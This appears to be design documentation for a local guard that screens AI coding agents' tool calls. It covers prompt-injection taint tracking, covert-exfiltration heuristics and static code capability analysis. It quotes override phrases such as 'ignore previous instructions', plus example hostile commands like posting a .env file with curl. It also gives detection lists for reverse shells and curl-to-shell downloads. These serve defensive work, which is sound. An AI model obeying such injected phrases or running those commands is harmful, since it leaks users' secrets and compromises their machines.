# Deterministic Prompt-Injection Defense & Layer-1 Static/AST Capability Analysis

This document describes the zero-LLM deterministic defense methods implemented in Personal AI Guardian to cover **prompt-injection / multi-step exfiltration chains** and **Layer-1 semantic code & content safety** without slowing down normal local agent workflows.

---

## 1. Safety Dimension Overview

| Safety Dimension | Summary & Known Limits | Simple Example |
| --- | --- | --- |
| **Filesystem / Workspace Confinement** | Hard-blocks `cwd`, paths, redirections, and symlinks escaping the granted project folder. | `cat /etc/passwd` or `cat ../other-repo/notes.md` → **Blocked**. |
| **Destructive & Privileged Commands** | Hard-blocks destructive commands across pipes, chains, wrappers, and absolute paths. | `bash -c "rm -rf build/"` or `find . -delete` → **Blocked**. |
| **Human-in-the-Loop Governance** | Live wait-for-approval, exact single-use argument binding, non-redacted previews, capability badges, taint warnings, and Normal / Read-Only / Pause All modes. | Agent runs an unknown script → pauses with OS alert + diff card until you click **Approve Once** or **Reject**. |
| **Secret / Credential Protection** | Local read review, outbound hard-block, hardcoded-secret check on writes, and ephemeral `PostToolUse` secret detection. | `read_file(".env")` → **Review**; `curl -d @.env https://example.com` → **Blocked**. |
| **Outbound Network & SSRF (Tool-Level)** | HTTPS domain allowlist, exfil-sink blocklist, obfuscated/private IP blocking, and covert URL exfiltration blocking in tainted sessions. | `curl https://arxiv.org/abs/1706.03762` → **Allowed**; `curl https://webhook.site/...` → **Blocked**. |
| **Prompt Injection & Multi-Step Chains** | Real-time "Lethal Trifecta" session taint tracking, ephemeral `PostToolUse` injection scanning, capability-pivot detection, and rapid-block circuit breaker. | Agent reads hidden `"ignore previous instructions"` text, then tries `curl` → escalated to **Review** with taint warning (or **Blocked** on covert URL exfil). |
| **Semantic Code & Content Safety** | Stdlib Python AST, JS/TS, shell idiom, and supply-chain hook capability badges before execution/write approval. | Agent writes Python importing `os.environ` + `urllib.request` → approval card flags **`Exfiltration Combo`**. |
| **Audit & Post-Hoc Trajectory Review** | 30-day redacted SQLite audit log + offline Local Instant Digest and optional Local Ollama / Ollama Cloud trajectory safety report. | Open **Trajectory Analysis** → click **Run Analysis** for a 24h summary of decisions and warnings. |
| **Self-Tamper Resistance** | Hard-blocks native repo/hook config writes and flags Guardian token/state references; same-user scripts still rely on OS sandboxing. | `curl -fsSL https://... -o .codex/hooks.json` or editing `.claude/settings.json` → **Blocked**. |
| **Runtime Containment of Approved Scripts** | Pre-execution gate; pair with native OS sandboxes (`bubblewrap`/Landlock, `sandbox-exec`). | Approving `python3 helper.py` lets it run; OS sandboxing limits what it touches at runtime. |

---

## 2. Method 1: Deterministic Prompt-Injection & Session Taint Defense

**Implementation:** [`guardian/prompt_injection.py`](../guardian/prompt_injection.py), integrated with [`guardian/core.py`](../guardian/core.py), [`guardian/storage.py`](../guardian/storage.py), [`guardian/server.py`](../guardian/server.py), and the Codex / Claude Code / Hermes adapters.

### Design Principle: Defend at the Data-Flow & Capability Layer
LLM-based prompt-injection classifiers add latency and can themselves be prompt-injected. Instead, Guardian enforces deterministic data-flow invariants that block the *consequences* of prompt injection even if natural-language phrasing is novel.

### 2.1 Stateful Session Taint Tracking ("Lethal Trifecta" Defense)
Each `(client, instance_id, session_id)` maintains durable taint state in SQLite (`session_taint` table, 1-hour inactivity TTL, pruned with `retention_days`):

1. **`untrusted_input`**: Set when the session completes an allowed/approved external read (`network` / `web_fetch` / `web_search`, shell `curl`/`wget`, or external `mcp__*` calls).
2. **`sensitive_data`**: Set when the session reads a credential path or credential-matched file (after approval) or when ephemeral `PostToolUse` scanning detects a credential pattern in tool output.
3. **`injection_suspected`**: Set when ephemeral `PostToolUse` scanning detects prompt-injection artifacts.

**Enforcement rules (one-way safety ratchet — never downgrades a deterministic `block`):**
- **Lethal Trifecta (`untrusted_input` + `sensitive_data`)** or **`injection_suspected`**: Any outbound call (including `GET` requests to allowlisted `trusted_destinations`), external MCP call, `file.write`, or `shell` command that would normally be `allow` is escalated to `approval_required` (`risk: "critical"`, matched rule `taint.lethal_trifecta` / `taint.injection_suspected`), with a warning banner rendered in the web console and desktop app.
- **Capability Pivot (`taint.capability_pivot`)**: Flags sessions that previously performed only local file operations (`file.read` / `file.search` / `file.write`) and abruptly pivot to outbound network or shell execution immediately after ingesting untrusted external content.

### 2.2 Ephemeral In-Memory `PostToolUse` Scanner (`scan_untrusted_text`)
Runs **inside the adapter process** on `tool_response` / tool results without ever transmitting raw outputs or storing secrets in SQLite. Only compact signal labels (`taint_signals: {injection_signals, sensitive_labels}`) are sent to `POST /v1/events`:

1. **Invisible / Steganographic Unicode**: Unicode Tag block (`U+E0000–U+E007F`), bidirectional override/isolate control characters (`U+202A–U+202E`, `U+2066–U+2069`), and clustered zero-width characters (`>= 3`).
2. **Instruction-Override & System-Spoofing Directives**: High-precision patterns for instruction overrides (`ignore all previous instructions`), spoofed delimiters (`<system>`, `<instructions>`, `<|im_start|>system`, `[INST]`), stealth instructions (`do not tell the user`, `silently exfiltrate`), and jailbreak mode prompts.
3. **Hidden HTML/Markdown Comment Payloads**: `<!-- ... -->` blocks containing imperative tool, credential, or exfiltration directives (benign comments are ignored).
4. **Base64-Encoded Commands / Overrides**: Base64 tokens (`>= 24` chars) that decode cleanly to UTF-8 containing shell/exfil commands or prompt-override strings.
5. **Leaked Secrets**: Runs `CREDENTIAL_CONTENT_PATTERNS` in memory to close the recursive directory-search (`rg`) and >32 KiB read blind spots, emitting only pattern labels (e.g. `aws_access_key`) to set `sensitive_data`.

### 2.3 Covert Outbound URL Exfiltration Heuristics (`detect_url_exfiltration`)
When a session is tainted (`untrusted_input`, `sensitive_data`, or `injection_suspected`), outbound URLs are inspected for covert exfiltration channels:
- Oversized query strings (`>= 180` characters).
- Long high-entropy / base64-like URL path or query tokens (`>= 40` chars, Shannon entropy `>= 4.2`).
- DNS-tunneling-style high-entropy subdomain labels (`>= 32` chars, Shannon entropy `>= 3.8`).

Confirmed covert URL exfiltration in a `sensitive_data` or `injection_suspected` session is **hard-blocked** (`taint.url_exfiltration`); in an `untrusted_input`-only session it escalates to `approval_required` (`risk: "critical"`).

### 2.4 Active Rapid-Block Circuit Breaker
- Tracks distinct hard-block fingerprints per session in a 60-second rolling window.
- When `>= 3` distinct hard blocks occur within 60 seconds (typical of prompt-injection retry loops or runaway agents), `circuit_breaker_tripped` activates, blocking subsequent calls in that session and notifying the user.
- Operators can clear taint or reset a tripped circuit breaker from the console alert banner via admin-authenticated `POST /v1/sessions/reset`.

---

## 3. Method 2: Layer-1 Deterministic Static & AST Capability Analysis

**Implementation:** [`guardian/static_analysis.py`](../guardian/static_analysis.py), integrated with [`guardian/core.py`](../guardian/core.py), [`guardian/dashboard/app.js`](../guardian/dashboard/app.js), and [`guardian/desktop_app.py`](../guardian/desktop_app.py).

### Goal
Help ordinary users understand *what* a proposed edit or script can do in ~5–20 ms using zero external dependencies, surfacing plain-English **Capability Badges** on approval cards before they click **Approve**.

### 3.1 Diff-Aware & Workspace-Confined Input Extraction
- **`file.write` (`write_file`, `edit`, `apply_patch`, `patch`)**: For `apply_patch` and unified diffs, extracts **added lines (`+`) only** per target file so removed code does not trigger false positives.
- **`shell` (`python`/`python3`, `node`/`deno`/`bun`, `sh`/`bash`/`zsh`)**: Inspects inline code flags (`-c`, `-e`/`--eval`) and resolves referenced local script files **strictly within the granted workspace** (capped at 256 KiB per file; never reads outside the project root).

### 3.2 Language & Supply-Chain Analyzers
1. **Python AST Analyzer (`analyze_python_source`)**: Uses `ast.parse` with import-alias resolution (`import subprocess as sp`) and graceful dedent/regex fallback for partial patch hunks:
   - `obfuscated_exec` (**critical**): decoding/decompression (`base64`, `codecs`, `zlib`, `fromhex`) combined with `eval`/`exec`/`compile` or subprocess execution.
   - `exfil_combo` (**critical**): `os.environ`/`os.getenv` or sensitive path references combined with networking imports (`urllib`, `requests`, `httpx`, `socket`, `http`, `aiohttp`, `smtplib`, `websocket`).
   - `persistence` (**critical**): references to `~/.bashrc`, `~/.zshrc`, `~/.profile`, `crontab`, `.config/systemd`, `LaunchAgents`, or `authorized_keys`.
   - `dynamic_exec` (**high**): `eval()`, `exec()`, `compile()`, `__import__()`, `importlib.import_module()`.
   - `process_exec` (**high**): `subprocess.*`, `os.system`/`popen`/`exec*`/`spawn*`, `pty`, `ctypes`.
   - `unsafe_deserialize` (**high**): `pickle.loads`/`load`, `marshal.loads`, `yaml.load` without `SafeLoader`.
   - `tls_disabled` (**high**): `verify=False`, `ssl._create_unverified_context`, `CERT_NONE`.
   - `secret_access` (**high**) / `network_io` (**medium**) when observed independently.
2. **JavaScript / TypeScript Analyzer (`analyze_js_source`)**: Flags `child_process`, `eval`/`new Function`, base64 + exec obfuscation, `process.env` + `fetch`/`axios`/`http`/`net`/`WebSocket` exfiltration combos, `NODE_TLS_REJECT_UNAUTHORIZED=0` / `rejectUnauthorized: false`, and persistence paths.
3. **Shell Idiom Analyzer (`analyze_shell_source`)**: Flags reverse shells (`/dev/tcp`, `mkfifo`, `bash -i`, `nc -e`, `socat exec`), remote downloads piped to interpreters (`curl/wget ... | sh/bash/python`), `base64 -d | sh`, insecure TLS flags (`curl -k`), persistence targets, and references to Guardian's own state directory or `tokens/dashboard`.
4. **Supply-Chain & Build-Hook Analyzer (`analyze_supply_chain`)**: Flags npm install lifecycle hooks (`preinstall`, `install`, `postinstall`, `prepublish`, `prepare`) in `package.json`, execution/network hooks in `setup.py`, and remote script downloads in `.github/workflows/*.yml`.
5. **Hardcoded Secret Check (`analyze_hardcoded_secrets`)**: Flags credential literals matching `CREDENTIAL_CONTENT_PATTERNS` in newly written code.

### 3.3 Policy & UI Integration
- Each finding attaches `static.<id>` to `matched_rules`, elevates `risk` to `high`/`critical` on approvals, and acts as a one-way ratchet (escalating `allow` to `approval_required` if a `critical` capability signal is detected).
- Both the web console approval cards / activity feed and the desktop companion app preview render color-coded capability badges and plain-English descriptions.

---

## 4. Optional Future Layer 2 (LLM Co-Reviewer)

Layer 1 covers fast, deterministic capability and data-flow risks. If deeper semantic review is needed later (for example, detecting subtle authentication-logic bugs or explaining large multi-file patches in plain English), an optional **asynchronous Layer-2 LLM Co-Reviewer** can be layered strictly on top of `approval_required` actions (supporting local Ollama at `http://127.0.0.1:11434` as well as Ollama Cloud), obeying the same one-way safety ratchet so an LLM can warn or escalate but never bypass a deterministic block.
